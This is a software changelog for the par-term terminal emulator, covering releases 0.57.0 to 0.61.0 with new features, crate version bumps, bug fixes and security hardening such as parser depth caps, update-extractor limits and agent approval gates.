# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

Recent releases use the six Keep a Changelog categories — Added, Changed, Deprecated, Removed, Fixed, Security. Older entries additionally use descriptive subsection labels (Performance, Architecture, Documentation, Refactored, Dependencies, Build, Code Quality, Testing) and a few carry timestamped compound headings; these are preserved for historical accuracy and map naturally onto Changed or Added. When present, a `### Security` subsection covers vulnerability fixes, dependency patches, and trust-boundary changes.

---

## [Unreleased]

## [0.61.0] - 2026-12-21

### Added

- **The agent roster sets a superseded claim apart.** On a par-mux daemon from core 0.100.3, a pane whose agent conversation another pane of the same agent has taken over stays on the roster, marked superseded. par-term now shows that marker in the status-bar roster hover and on the palette row, counts the pane in its own `superseded` group instead of under blocked, stalled or done, drops its question, blocked and done-unseen badges on the pane and its tab, and skips it in the next-agent shortcut. The palette keeps the row, with the state the pane reported, after every row that still needs a look. The roster also refreshes in the background when the marker can have changed instead of waiting for the next attach, and a telemetry roster refresh no longer clears done-unseen marks. See [MUX.md](docs/features/MUX.md).
- **`adv-driver`, an attack-surface driver for sandbox adversarial campaigns.** A `dev-tools`-gated binary (`cargo run --features dev-tools --bin adv-driver`) that exercises the surfaces hostile input can reach — the shader transpiler, the self-update extractor, the MCP JSON-RPC server, the ACP harness, the tmux layout parser, session lifecycle and the par-mux protocol — so a campaign runs one driver against a sandboxed build and every finding carries a repro script. Round 1 of the campaign produced the hardening fixes below. The campaign doc and its round archive live in [.adversarial-campaign.md](.adversarial-campaign.md). For external test drivers, the shader transpile entry points are now public (`transpile_glsl_to_wgsl` and `transpile_glsl_to_wgsl_source` in `par-term-render`), as is `par-term-update`'s `extract_bundle`.

### Changed

- **Two release rules for the published crates, enforced by `make check-published`.** The root `par-term` crate now pins every sibling crate exactly (`version = "=x.y.z"`): a caret requirement let a later sub-crate patch change what an installed par-term resolved, and the published 0.58.0 stopped compiling once `par-term-settings-ui` 0.24.3 arrived requiring `par-term-config` 0.22. A sub-crate whose requirement on a sibling workspace crate moves to an incompatible version must take an incompatible bump of its own, because a caret requirement on the previous version would otherwise select the new one and inherit the move; `par-term-settings-ui` 0.24.3 should have been 0.25.0. External dependencies are out of scope, so a private bump of one does not force minor bumps through every dependent.
- **Updated the terminal core and bundled par-mux to 0.100.5** (from 0.100.2). From 0.100.3: OSC 8 labeled hyperlinks survive par-mux attach and re-seed end to end, so a labeled link on screen at attach stays clickable, and a displaced agent claim stays on the roster marked superseded (see Added above). From 0.100.4: the cursor follows its line through a width reflow and a wide character clipped at the new edge is cleared, so resizing no longer strands the cursor a line away from its text; the daemon's `--stop` reaches its signal fallback when an at-capacity daemon closes the connection first (macOS EINVAL); the `PTY_SPAWN` log line redacts secret-shaped env assignments; and Linux release binaries, the bundled daemon included, build against the glibc 2.17 floor. From 0.100.5: the daemon's accept loop survives a low descriptor limit by holding a reserve instead of spending the whole table on new panes and refusing every client including `--stop`; par-mux carries the ten par-term adversarial round-1 fixes (installed-manifest text is rendered inert, `--stop` exit codes match the documented contract, a value flag with no following token is a usage error, `report-state -s unknown` is accepted as the explicit no-op, `split-window -t NAME` resolves through pane title, window name and session name, and plugin hook children are reaped with their status logged); and the tmux control parser accepts the 3-field and bare `%layout-change` short forms instead of dropping them. Restage the bundled daemon with `scripts/build-par-mux.sh` after installing. A lockfile refresh picks up cipher 0.5.3 and fearless_simd 1.4.0 transitively.
- **Sub-crate versions for this release**: `par-term-acp` 0.7.3, `par-term-ssh` 0.2.7, `par-term-config` 0.22.2, `par-term-fonts` 0.5.2, `par-term-input` 0.2.4, `par-term-keybindings` 0.3.2, `par-term-mcp` 0.3.4, `par-term-scripting` 0.4.3, `par-term-terminal` 0.12.2, `par-term-tmux` 0.3.6, `par-term-update` 0.6.5, `par-term-mux` 0.7.5 and `par-term-render` 0.16.2 — every crate whose packaged files or core-pin line differ from its crates.io copy, carrying the fix work below, plus the root crate 0.61.0 for the roster feature and `adv-driver`. `par-term-badge` 0.1.1, `par-term-integrations` 0.1.1 and `par-term-settings-ui` 0.24.4 are unchanged; their caret requirements on the bumped siblings already admit the new patch versions, so their published manifests stay identical.

### Fixed

- **A hostile tmux layout can no longer abort the parser.** `TmuxLayout::parse` caps container nesting at 256 levels and returns no layout past it instead of overflowing the stack; `LayoutNode`'s `Drop` is iterative and its `Debug` output is depth-capped, so deep-but-parseable trees cannot overflow either. Legacy `%layout-change` lines — the 3-field form tmux ≤ 3.0 sends and the bare id-only form — are padded instead of dropped silently, and the tmux layout checksum is computed and compared with a mismatch logged rather than trusted (par-mux emits placeholder checksums). `par-term-tmux` shares these fixes.
- **Closing the active tab activates a visible successor.** The close paths picked the post-close successor by raw index over all tabs including hidden ones; when that successor was a hidden tab (a tmux gateway tab or a par-mux hidden last-pane tab), its content rendered while the visible-only tab bar highlighted nothing. The successor is now the nearest visible tab at or after the closed index, else the nearest visible before it.
- **The session log records the `r` resize event on the direct pixel-resize path.** The window Resized handler resizes every tab terminal through `TerminalManager::resize_with_pixels`, a path no recording seam covered, so every production cast kept its birth-size header and carried zero `r` events; replays then reconstructed at the wrong geometry and fabricated corruption. The post-resize geometry is recorded onto the tab's session logger, guarded for tmux/mux display tabs whose `tab.terminal` is the hidden shell outside the recorded mirror stream.
- **The MCP server validates what it acts on.** `config_update` checks each value against its key's expected type before any disk write; the screenshot tool bounds its wait at 800 ms and cleans up its request file; and JSON-RPC ids echo verbatim (`serde_json::value::RawValue`) instead of being re-parsed, so a float id stays a float. `par-term-mcp` shares these fixes.
- **An ssh config `Match` block no longer leaks its options into the previous `Host`.** Pending options are flushed when a `Match` line arrives — the evaluation itself is still not implemented and logs a warn — `keyword = value` splits only when `=` directly follows the keyword, and `known_hosts` entries with globs or negations are skipped with a warn instead of mis-matching. `par-term-ssh` shares these fixes.
- **Config and font loads reject what they cannot honor.** A non-finite or non-positive `font_size` is a load error rather than corrupting every glyph metric later; unparsable keybinding warnings name the key and action; and a font face whose sfnt tables are missing, out of order or carry an out-of-range `unitsPerEm` is refused instead of handed to the shaper. `par-term-config` and `par-term-fonts` share these fixes.
- **The self-update extractor is bounded and clamps what it extracts.** Unix mode bits are clamped to `0644`/`0755` semantics at extraction — setuid, setgid, sticky and group/other write bits stripped; streaming caps of 128 MiB per entry and 1 GiB total abort a zip bomb mid-write; a zero-file extraction is an error; manifest entry paths reject absolute and parent-dir components at load; install-origin preflight refuses a Homebrew or cargo install before any network traffic; `UpdateError::Network` carries a stable display marker for exit-code mapping; and error messages escape control bytes and bound to 200 characters. `par-term-update` shares these fixes.
- **The GLSL transpiler survives hostile input and its output is bounded.** A pre-parse bracket scanner caps nesting at 128 and returns a clean error where naga's recursion previously overflowed (SIGABRT); emitted WGSL indentation is collapsed so output grows linearly; `mainImage` parameters are matched by type and qualifier with alpha-renaming instead of by literal names; `gl_FragCoord` is seeded inside `mainImage`; `#version` directives and a UTF-8 BOM are stripped; and diagnostics are truncated and rendered via `Display`. `par-term-render` shares these fixes.
- **The ACP harness fails loudly instead of hanging or leaking terminal escape codes.** `initialize` is bounded by a real timeout (the lesser of `--timeout-seconds` and 30 s) instead of hanging past both; an agent that dies mid-prompt exits 3 with a clear stderr line instead of 0; agent message chunks pass `sanitize_terminal_text` before stdout and the transcript, so OSC 52, OSC 0 and SGR no longer escape through; `protocolVersion` must equal the offered version; `--par-term-bin` is validated (exists, is a file, executable); and `--transcript-file` refuses to clobber without `--append-transcript`. `par-term-acp` shares these fixes.

## [0.60.1] - 2026-12-17

### Changed

- **Updated the terminal core and bundled par-mux to 0.100.2.** par-mux repairs the 42 defects of a second adversarial review. A control client that half-closes its socket after one command still reads its reply, a connection closed for a protocol violation delivers the error reply first, a `-t` target with a control character is refused instead of being pasted into a protocol line, `--stop` and `--restart` against a stopped or wedged daemon wait on one reply deadline instead of forever, `--stop` exits non-zero when the final state save fails, and restore re-validates the saved tree instead of trusting it. One wrong-typed config value now costs that key instead of the whole config file. Resize reflow keeps every cell: lines that hold wide characters are no longer deleted at one column, and the cursor line's overflow wraps instead of truncating. A name or title with an apostrophe (`rename-window -t @N it's docs`) is accepted again, after the 0.100.0 quote-balance gate refused it as an unterminated quote. Restage the bundled daemon with `scripts/build-par-mux.sh` after installing.
- **Sub-crate versions for this release**: every sub-crate except `par-term-acp` gets a patch bump, because the crates.io copies of several still carried the dependency versions of an earlier release: `par-term-badge` 0.1.1, `par-term-config` 0.22.1, `par-term-fonts` 0.5.1, `par-term-input` 0.2.3, `par-term-integrations` 0.1.1, `par-term-keybindings` 0.3.1, `par-term-mcp` 0.3.3, `par-term-mux` 0.7.4, `par-term-render` 0.16.1, `par-term-scripting` 0.4.2, `par-term-settings-ui` 0.24.4, `par-term-ssh` 0.2.6, `par-term-terminal` 0.12.1, `par-term-tmux` 0.3.5 and `par-term-update` 0.6.4. Published at 0.58.0 and unchanged since, `par-term-badge`, `par-term-integrations`, `par-term-input`, `par-term-keybindings`, `par-term-mcp` and `par-term-tmux` still required `par-term-config` 0.21; `par-term-settings-ui` 0.24.3, published at 0.59.0, still required egui 0.37; and `par-term-render`, `par-term-scripting` and `par-term-terminal`, published at 0.60.0, still required the terminal core 0.99. A build of the published `par-term` 0.60.0 from crates.io therefore resolved several versions of each, and a scratch build of it fails on mismatched egui types. `par-term-config` and `par-term-ssh` now carry the notify 9 and mdns-sd 0.22 requirements that 0.60.0 moved to, and `par-term-fonts` and `par-term-update` follow the config bump. The library sources are unchanged; `par-term-mux` 0.7.4 also carries a compat integration test that waits for the pane's readiness marker before it types. `par-term-acp` is unchanged from 0.60.0.

### Fixed

- **Resizing a window no longer leaves blank strips at the right and bottom of a full-screen program.** The `snap_window_to_grid` setting asked the window system for a cell-aligned size on every resize event of a drag. macOS holds those requests until the drag ends and then honors them back to back, so the terminal passed through every cell size the drag had crossed within a few milliseconds. An alternate-screen grid cropped by the smallest of them and regrown stays blank, because the program sees no net size change and never repaints. A resize now arms one alignment request, sent after the window has stopped changing size for 250 ms and is no longer in a live resize. See [TROUBLESHOOTING.md](docs/guides/TROUBLESHOOTING.md#blank-strips-at-the-right-or-bottom-after-resizing-a-window).
- **A pane backed by a par-mux daemon redraws at its new size after a layout change.** A resize that found the terminal lock busy was skipped and never retried. The daemon had already resized the PTY, so the program redrew at the new size while the pane's stale local grid clipped it at the old bounds, leaving the bottom and the side blank until a later resize won the lock. A lock-contended resize is now parked and applied on a later frame.
- **A sign-in URL that a program paints across two rows opens whole.** URL detection joined rows only where the terminal's own line-wrap flag marked the continuation. Some programs paint each row of a long sign-in address separately, with no wrap marker, so Cmd+click (Ctrl+click on Windows and Linux) opened only the first row. An `http` or `https` address with a query string that reaches the right margin is now joined with a row that continues the query at column zero. See [MOUSE_FEATURES.md](docs/features/MOUSE_FEATURES.md#known-fixes).

## [0.60.0] - 2026-12-13

### Added

- **File drops report where they landed (DECSET 2032).** A program that enables drop-target reporting (DECSET 2032) receives the 1-based cell a dropped file landed on, written ahead of the quoted path in the same write, so a program that lays out several drop targets of its own — the par-mux attach TUI, for example — can route the drop to the part of its layout under the pointer instead of its active target. The report is sent only to programs that asked; the cell is clamped to the grid; and a drop with no cell under the pointer writes the path alone, as before. See [MOUSE_FEATURES.md](docs/features/MOUSE_FEATURES.md#file-drag-and-drop). `par-term-terminal` 0.12.0 (the drop-cell writer and reporter accessor) is a minor bump.

### Changed

- **Updated the terminal core and bundled par-mux to 0.99.0.** A program can ask for drop-target reporting (DECSET 2032, core 0.98.0) and par-term answers drops into that program with the cell they landed on. The bundled par-mux daemon limits each new pane's live scrollback (`[daemon] scrollback-lines`, default 10 000) and can cap the cells reserved across all live panes (`scrollback-budget-cells`, default unlimited); the attach TUI can recolor its borders, per-pane borders and scrollbar thumb at runtime (`prefix b` cycles border colors, `prefix m` colors the focused pane, a settings-dialog row recolors scrollbar thumbs), and promoting a pane to a tab names the tab, refusing a name a tab of the session already shows. A par-mux attach roster badge calms when the pane's agent has answered (core 0.98.0), and a daemon and client built from the same commit no longer warn of a version mismatch (core 0.97.0). Restage the bundled daemon with `scripts/build-par-mux.sh` after installing.
- **Updated dependencies.** egui/egui-wgpu 0.38, harfrust 0.16.2 (`TextShaper::shape_text` takes the font bytes as `SharedFontBytes`), notify 9, muda 0.22, rfd 0.18, mdns-sd 0.22, and the Rust toolchain to 1.100.1, plus a lockfile refresh of 16 patch/minor bumps. Breaking for library consumers of `par-term-fonts` and `par-term-render` (egui types in the public render API).
- **Sub-crate versions for this release**: `par-term-fonts` 0.5.0 and `par-term-render` 0.16.0 (breaking 0.x minor bumps — the `SharedFontBytes` shaping parameter and egui 0.38 in the public render API), `par-term-terminal` 0.12.0 (minor bump — the drop-cell report, its reporter accessor and the exit-callback wake), `par-term-scripting` 0.4.1 and `par-term-update` 0.6.3 (patch bumps). All other crates are unchanged from 0.59.0.

### Fixed

- **Copying the same text twice writes the clipboard again.** The OSC 52 clipboard bridge skipped a repeated identical write when the clipboard had changed by another route in between — a local copy, another app, a clipboard manager. The bridge deduplicated on content alone, and nothing invalidated that state when the clipboard changed outside the app, so the par-mux attach TUI flashed "copied N lines" while a paste kept producing the older text. The bridge now treats any pending OSC 52 payload as a new request: it consumes the pending payload from the terminal the user is looking at (the focused pane mirror in mux tabs, else the tab terminal), and a payload whose system-clipboard write fails is kept and retried on the next poll unless a newer payload arrived meanwhile. `par-term-terminal` 0.12.0 shares this fix.
- **An inactive tab reacts the moment its shell exits.** The tab refresh loop had no wake on child death, so a shell that died without final output could leave the tab on screen up to a second (the backoffed poll interval) before the window noticed. The refresh loop now wakes through the terminal core's exit callback (core 0.99.0), which fires on the PTY reader thread at EOF and on whichever thread observes the exit.

## [0.59.0] - 2026-12-01

### Added

- **Cell borders: the draft `DCS 1 + b` protocol renders and is user-toggleable.** An app declares styled lines on cell edges and centrelines and the terminal draws them: three new draw phases in the pane compositor (outside fills, below-text strokes, above-text strokes as solid-pixel text quads so they survive custom background shaders), with border rectangles generated by the geometry engine shared with par-term-emu-core-rust 0.93.0 — no second engine and no extra shaders. The new `cell_borders` setting (default **on**, toggle in Advanced › Terminal Emulation › Cell Borders) gates parsing, the capability reply and the drawing at once: with it off no capability reply is sent, and borders already requested stay in the grid but stop being drawn. Applies live to running panes. See [CELL_BORDERS.md](docs/features/CELL_BORDERS.md). `par-term-config` 0.22.0 (the `Cell::border_id` field) and `par-term-render` 0.15.0 (the border emitter) are breaking (0.x minor) bumps.

### Changed

- **Updated the terminal core and bundled par-mux to 0.95.0.** A par-mux attach render client now resizes each pane emulator in the same reflow mode as the daemon's pane, so an `xterm-resize-reflow` refit that changes a pane's row count no longer leaves the client grid one row off with updates landing as duplicate partial lines (core 0.94.0). A streaming mirror's size report no longer counts as viewing its window's active pane (core 0.94.0), and `pane-info` reports `tui_viewers`, the number of attach TUIs showing a pane (core 0.94.0). A streaming viewer that declares `cell_border_support` after connecting is answered with the session's border snapshot in the same frame as the refresh reply (core 0.95.0). Restage the bundled daemon with `scripts/build-par-mux.sh` after installing.
- **Sub-crate versions for this release**: `par-term-config` 0.22.0 and `par-term-render` 0.15.0 (breaking 0.x minor bumps — the `Cell::border_id` field and the cell-border emitter), `par-term-terminal` 0.11.0 (minor bump — new public accessors for the border store, the shell-integration fields and cwd/action polling), `par-term-settings-ui` 0.24.3 (patch bump). All other crates are unchanged from 0.58.0.

### Fixed

- **Cell borders rendered only the last bordered cell of a pane, and above-text border strokes drew twice.** The emitter cleared its staged-quad lists once per bordered cell but wrote them back only after the whole pane, so a TUI frame with many bordered cells drew one cell's borders; the lists now accumulate for the pane. The text draw range also spanned the above-text border quads while the separate border-above phase drew them again, double-blending their antialiased edges. Both defects shipped with the rendering half of the cell-borders work before any release; no published build contains them.

## [0.58.0] - 2026-11-28

### Added

- **New setting `scrollback.compact_scrollback`, off by default.** With it on, a line is stored without its trailing blank cells when it leaves the screen, so scrollback memory follows the text on each line. Seven terminals with a full 10,000-line history of shell output need about 200 MB instead of about 450 MB at 156 columns, and about 200 MB instead of about 810 MB at 280 columns. Full-screen TUI programs write to the alternate screen, which never enters scrollback, so for them the setting changes nothing. In compact mode, text copied or exported from history lines carries no trailing blank padding. The toggle is in Settings under Advanced, Terminal Emulation, Scrollback, as "Store short lines without trailing blanks". See [SCROLLBACK.md](docs/features/SCROLLBACK.md).
- **`make bench-frame-path`** times viewport cell extraction without a window, at 200x50 and 400x120. It is a timing to compare between builds, not a pass/fail check. See [MEASURING_PERFORMANCE.md](docs/guides/MEASURING_PERFORMANCE.md).
- **`par_term_render::GpuContext::for_window`** builds a window's instance, surface, adapter and device in one step. The settings window now uses the same backend selection as the terminal renderer, so both windows pick the same GPU on a machine where the old macOS policy (`Backends::all()`) could disagree with the terminal policy.
- **`par-term-config` exposes the single `// control` directive grammar**: `tokenize_control_directive` (quote-aware tokenizer with malformed-token reporting) and `attached_control_fallback_literal` (the GLSL fallback literal per control kind and uniform type). The shader transpiler in `par-term-render` now consumes these instead of its private copy, so the settings UI and the compiled shader can no longer disagree about a directive; an unterminated quote in a directive is now reported by the transpiler instead of silently accepted.

### Changed

- **`par-term-fonts` shapes text with harfrust instead of rustybuzz (breaking for library consumers).** `rustybuzz` is unmaintained (RUSTSEC-2026-0206), so `TextShaper` is ported to harfrust, the maintained port of the same HarfBuzz algorithm. Shaping output is unchanged: glyph ids, clusters and advances match the old shaper for Latin with and without ligatures, Arabic in both directions, Devanagari and Thai. The shaper now sets the script of every run itself, from the first character that has one, because harfrust applies no OpenType feature to a run without a script. `rustybuzz`, `core_maths`, `unicode-ccc` and `unicode-bidi-mirroring` leave the dependency graph; `unicode-script` joins it. The crate's version is now 0.4.0, a breaking (0.x minor) bump that it shares with the face-index fix under Fixed.
- **The profile badge is its own crate, `par-term-badge`.** The badge state, format interpolation and egui rendering move out of the root crate unchanged. `par_term::badge` still re-exports everything, so nothing changes for callers.
- **The render path allocates less per frame (breaking for library consumers).** Three per-frame costs are removed when nothing has changed. Scrollbar and separator marks are reused instead of cloned every frame. A pane's title is built from data the renderer already holds, so it no longer takes two blocking terminal locks per pane per frame, and the decorated title is kept while its inputs are unchanged. A pane's inline graphics are shared with the frame snapshot instead of cloned graphic by graphic. **API changes:** `TerminalFrameSnapshot` no longer has public `graphics`, `scrollback_graphics` and `virtual_placements` fields; use `all_graphics()`, `graphics_on_screen()`, `graphics_in_scrollback()` and `virtual_placements()`. `TerminalFrameSnapshot` gains a `cwd` field and `TerminalManager` gains `scrollback_marks_version()`, both additive. `PaneRenderInfo::graphics` and `PaneRenderInfo::virtual_placements` are now `&[TerminalGraphic]` rather than `Vec<TerminalGraphic>`. The crates' versions are now `par-term-terminal` 0.10.0 and `par-term-render` 0.14.0, breaking (0.x minor) bumps. Two more per-frame allocations are removed in the same way: a tab's par-mux view is rebuilt only when its inputs change, and the pane layout (pane ids, numbers and dividers) is described in buffers reused between frames, which for six panes takes the layout from 23 heap allocations per frame to 2. With the status bar shown, the session variables it draws with were copied on every frame for the egui closure; the bar now keeps its copy and takes a new one only when the variables change (`SessionVariables` gains `PartialEq`, additive). The move-tab candidate list is shared with the frames that draw the menu instead of being copied twice per frame. **Also breaking in `par-term`:** `PaneNode::collect_dividers` now takes `dividers: &mut Vec<DividerRect>` and returns nothing instead of returning a `Vec`, and `TabBarUI::set_move_tab_context` takes `Arc<[(WindowId, String)]>` instead of `Vec<(WindowId, String)>` for its candidates.
- **A window with no input and no output for 60 s stops drawing until something happens.** Cursor blink, the status-bar clock and an animated background shader pause, and the GPU driver's per-frame memory is released. Any input, output in any pane, or a display change resumes drawing at once. The clock and the cursor stay still while the window is idle, and the first interaction after a long idle carries a short delay.

- **`par-term-scripting`'s plugin git API returns a typed error (breaking for library consumers).** `plugin_git::add`, `update_fetch`, `update_apply` and `remove` now return `Result<_, par_term_scripting::ScriptError>` — a thiserror enum (`Git`, `Manifest`, `Process`, `Other`) — instead of formatted `String`s, so callers can match on the failure kind. `Display` still renders the same user-facing sentences; the Settings UI and the `par-term plugin` CLI keep their wording. The next publish of the crate is a breaking (0.x minor) bump.

- **Updated the terminal core and bundled par-mux to 0.92.0.** Chunked Kitty graphics transmissions survive interleaved probe/put commands — an `a=q` probe or `a=p` put arriving between the `m=1` chunks of a transmission no longer wipes or hijacks the assembler (core d9352277/e1a184da). The mux client also caps queued notifications and reconnects on overflow instead of letting the queue grow indefinitely, and restored agents launched by par-mux retain their original launch options when resuming. Restage the bundled daemon with `scripts/build-par-mux.sh` after installing.
- **Custom shaders now use Shadertoy coordinates — breaking for custom shaders.** `fragCoord` is bottom-left origin (y-up) inside `mainImage`, matching Shadertoy; it used to be top-left. `iMouse` and `iFocusedPane` were already y-up and now agree with `fragCoord`. Channel sampling flips to match: `texture()`/`textureLod()` on `iChannel0`-`iChannel4` take y-up uvs and return the image or terminal upright, and textures are sampled raw (no sRGB decoding), so images render at source-file brightness. Cursor uniforms (`iCurrentCursor.xy`, `iPreviousCursor.xy`) are y-up, and the cursor rect's `zw` follows the cursor style — an underline cursor's rect is the thin strip on the cell's bottom edge. `point` controls are y-up uv, and `iMouse` reads `(0, 0, 0, 0)` until the mouse has been reported. Bundled shaders are migrated automatically. **Upgrade impact:** a shader you wrote for the old top-left convention renders upside down or misplaces cursor effects. Port it to y-up, or restore the old coordinates at the top of `mainImage` with a y flip (`fragCoord.y = iResolution.y - fragCoord.y;`), flipped channel sampling, and converted cursor rects — full steps in the [migration guide](docs/guides/MIGRATION.md#v0580--custom-shaders-use-shadertoy-coordinates).
- **A `--log-level` given on the command line now holds for the whole run.** A settings save or a config reload no longer replaces it, and changing the log level in Settings has no effect while the flag is set. See [LOGGING.md](docs/LOGGING.md).
- **Keyboard input goes through one FIFO writer per terminal instead of one async task per key event.** When a terminal is busy, a key press can be refused with a toast instead of waiting on the UI thread.
- **A config file edited outside the app applies about half a second after the last write of a burst.** One process-wide watcher loads the config once and hands it to every window. Saves made by the app itself no longer trigger a reload.
- **The `PERF` debug log line has new fields.** `Graphics=` is gone. `Build=` is the time spent building pane instance buffers, and `LockMiss=` counts the gathers that fell back to stale cells because a terminal lock was contended.
- **Public items with no caller are removed from four library crates.** `par-term-config` loses `Config::checked_shader_path`, `Config::shader_channel_paths`, `Config::shader_cubemap_path`, `Config::should_prompt_shader_install`, `shader_metadata::parse_shader_metadata_from_file` and `shader_metadata::parse_cursor_shader_metadata_from_file`. `par-term-fonts` loses `FontManager::find_range_font_index` and `FontManager::get_font_data`. `par-term-keybindings` loses `KeybindingRegistry::lookup`. `par-term-terminal` loses `TerminalManager::has_updates`. The next publish of each crate is a breaking (0.x minor) bump.
- **Sub-crate versions for this release**: `par-term-config` 0.21.0, `par-term-keybindings` 0.3.0, `par-term-scripting` 0.4.0, `par-term-terminal` 0.10.0, `par-term-render` 0.14.0, `par-term-fonts` 0.4.0 (breaking 0.x minor bumps — removed public items, the typed plugin-git error, the harfrust shaper and the face-index fix, and the frame-snapshot render API), `par-term-acp` 0.7.2, `par-term-ssh` 0.2.5, `par-term-mcp` 0.3.2, `par-term-input` 0.2.2, `par-term-tmux` 0.3.4, `par-term-update` 0.6.2, `par-term-mux` 0.7.3, `par-term-settings-ui` 0.24.2 (patch bumps), and the first publishes of `par-term-badge` 0.1.0 and `par-term-integrations` 0.1.0.

### Removed

- **Public items with no caller are removed from `par-term-config`.** `ActionSplitDirection::label` and the `display_name` methods on `InstallPromptState` and `SmartSelectionPrecision`. The next publish of the crate is a breaking (0.x minor) bump.

### Fixed

- **Terminals track OSC 7 working-directory reports again.** The core 0.92.0 update briefly stopped terminals from opting back in, so semantic history and session restore saw stale directories; terminals opt back in under the new core API.
- **Terminal-level settings apply to windows that have no renderer yet.** A settings change made before a window's renderer exists is now applied when the renderer arrives instead of being dropped.
- **Inline graphics textures are released when the core removes a graphic.** An image deleted by the terminal application frees its GPU texture instead of staying resident until the window closes.
- **A detached tab's PTY teardown happens off the event loop**, so closing a detached tab no longer stalls the UI while the child exits.
- **The scrollbar strip is reserved only where a scrollbar can appear**, so panes and tabs no longer lose a column of width to an empty gutter.
- **A paste in a plain local shell goes through the same queue as keystrokes**, so a large paste can no longer write the PTY directly while the input writer is mid-sequence.

- **Text is shaped against the same font face that draws it (breaking for library consumers).** The shaper always read face 0 of a font's data and ignored which face had been selected, so for a font that ships in a collection (`.ttc`) the glyph positions could come from a different face than the glyphs. `FontData` now reports its face index, and `TextShaper::shape_text` takes the face index as a new parameter before `options`. A face that does not exist shapes nothing instead of falling back to face 0. The next publish of `par-term-fonts` is 0.4.0.
- **File-transfer polling no longer copies payload bytes.** The per-poll scan now reads payload-free summaries, so an in-flight download is no longer memcpy'd on every poll; with a 50 MB transfer in flight the removed work measured at about 10 ms per second of main-thread time, all of it the payload copy.
- **The frame path no longer blocks on terminal locks.** Each terminal is read once per frame through one non-blocking snapshot. The pane path used to take about 13 blocking lock pairs per pane per frame. A pane whose terminal is busy keeps its previous cursor, marks and graphics instead of drawing nothing.
- **A pane whose cells did not change reuses its GPU instance buffers** instead of being rebuilt and uploaded again on every drawn frame.
- **Agent-usage and plugin upkeep run from a 250 ms poll instead of inside rendered frames.** An idle window keeps both current without redrawing.
- **An open search bar no longer re-runs the scrollback search on every frame.** The search runs when the query, the search settings or the terminal content changes, and a scripted search used 67 percent less CPU.
- **Less idle and per-frame work on several paths.** An inactive tab follows `inactive_tab_fps` and backs off further while it stays inactive. Static inline graphics are not uploaded to the GPU again on every frame. A glyph that no font can render is remembered instead of being looked up again on each frame. The event loop busy-polls only while an upload's progress is changing. The Settings window hands its config to terminal windows only when a control changed it.
- **Surface errors are classified by the typed wgpu result**, not by a substring of its `Debug` text.
- **A failed directory sync during an atomic save is logged** instead of being discarded.
- **A shader re-install that only skips files names the release it compared against.**
- **Documentation that contradicted the code is corrected.** CONTRIBUTING.md describes the real lock types and both logging systems. The troubleshooting guide has a working slow-frame recipe and a section on known performance limits. The config reference has rows for `xterm_resize_reflow` and `codepoint_emoji_widths`. README.md links the troubleshooting guide and keeps only the current release notes.

### Security

- **Incoming file transfers can require a per-request confirmation.** A new `security.file_transfer_confirmation` option — `never`, `downloads`, `uploads`, `both`, default `uploads` — gates each transfer behind a native dialog; a transfer is admitted only after acceptance, bytes are written under the terminal's PTY lock in bounded batches, and a grant dies with the tab, the terminal, the PTY incarnation or the window that asked. The default keeps existing download behavior unchanged; existing configurations receive downloads without a prompt unless they opt in. It is in Settings under Security. See [FILE_TRANSFERS.md](docs/features/FILE_TRANSFERS.md).
- **Agent file writes outside the safe roots need a per-write approval.** The ACP `fs/write_text_file` call shows the path, the size and a bounded content preview before it writes. The headless harness denies these writes.
- **Every agent screenshot request needs an approval.** The screenshot routes check the agent screenshot-access setting, ask for an approval bound to the request, and allow one capture per second. `ai_inspector_auto_approve` is not honored for screenshots.
- **The `WriteText` approval shows the whole payload**, and a payload over 2,000 characters is refused before it is queued, so an approval never covers text that was not shown.
- **SSH profiles cannot restore `ProxyCommand` through extra arguments.** `ssh_extra_args` keeps an allowlist of 10 short flags and 24 option keys. Anything else is dropped, including OpenSSH's whitespace `Key value` form.
- **The shell-integration installer verifies every download** against a SHA-256 manifest published with the release, and downloads only from an immutable source commit. It refuses to install when the release has no manifest.
- **MCP and IPC input is bounded.** MCP stdin lines are capped at 1 MiB and IPC files at 16 MiB, and an oversized input is rejected whole. GUI-written IPC responses and watch files are readable by their owner only.
- **The MCP server logs method names and byte counts, not bodies.** Full bodies are written only with the opt-in `PAR_TERM_MCP_TRACE`.
- **Script audit records are visible by default and no longer hold payloads.** Each record carries the outcome and the sizes.
- **Auto-context redaction covers quoted values, the short options `-p`, `-P` and `-u`, and URL credentials.**
- **Dynamic profiles send their credential headers only to the origin they were configured for.** Redirects are followed by hand, and the headers are dropped when a hop leaves that origin.
- **Notifications and plugin I/O are bounded.** Untrusted OSC notifications are capped and rate-limited in the debug log, the mux notification drain is capped at 256 per tick, and script plugin I/O is bounded. The OSC 52 clipboard poll takes a read lock and runs at most every 50 ms.
- **The shell-integration rc block escapes paths for each shell dialect**: bash, zsh, fish and PowerShell.
- **The ACP harness writes only cosmetic config keys** from its `--apply-config-updates` path. Other keys are refused.
- **The release workflow defaults to `contents: read`.** Only the jobs that publish hold `contents: write`, and no job requests `id-token`.
- **The macOS `/etc` blocklist applies after paths are canonicalized.**
- **One dependency advisory is closed.** The image dependency no longer enables its unused AVIF encode path, which removes the unmaintained `paste` crate from the dependency graph. `deny.toml` records each remaining advisory with its dependency path.

## [0.57.0] - 2026-11-23

### Added

- Semantic history detects bare relative paths like `docs/guide.html`: one or more `name/` components followed by a filename with an extension, after whitespace or at line start. A bare-relative match is only clickable when the path exists under the pane's current working directory. See [SEMANTIC_HISTORY.md](docs/features/SEMANTIC_HISTORY.md).

### Changed

- **Core bumped to `par-term-emu-core-rust` 0.89.0**, which also rebuilds the bundled par-mux daemon — restage it with `scripts/build-par-mux.sh` after installing. Headlines: the daemon's idle cadence stops burning CPU while in-process servers sit idle (core a3d57308); passthrough attach output is fenced by replay generation, so a replay-covered `%output` chunk arriving after the reply no longer double-applies onto the shadow emulator and host screen (layered on 0.88.0's `gen=` stamping that ended the daemon-restart holed-grid corruption class); the DECSERA selective-erase fuzz panic is fixed; agy (Antigravity CLI) joins the detectable agent hook integrations; `par-mux --cmd doctor` grades a Developer-ID-signed self-responsible daemon `stable-identity` instead of `tainted`; and the daemon's state-file claim takes a real `LockFileEx` lock on Windows. The 0.88.0/0.89.0 streaming-server changes (SEC-002 legacy-password-hash refusal default, CSP script nonces, minisign-signed release artifacts) do not touch par-term.
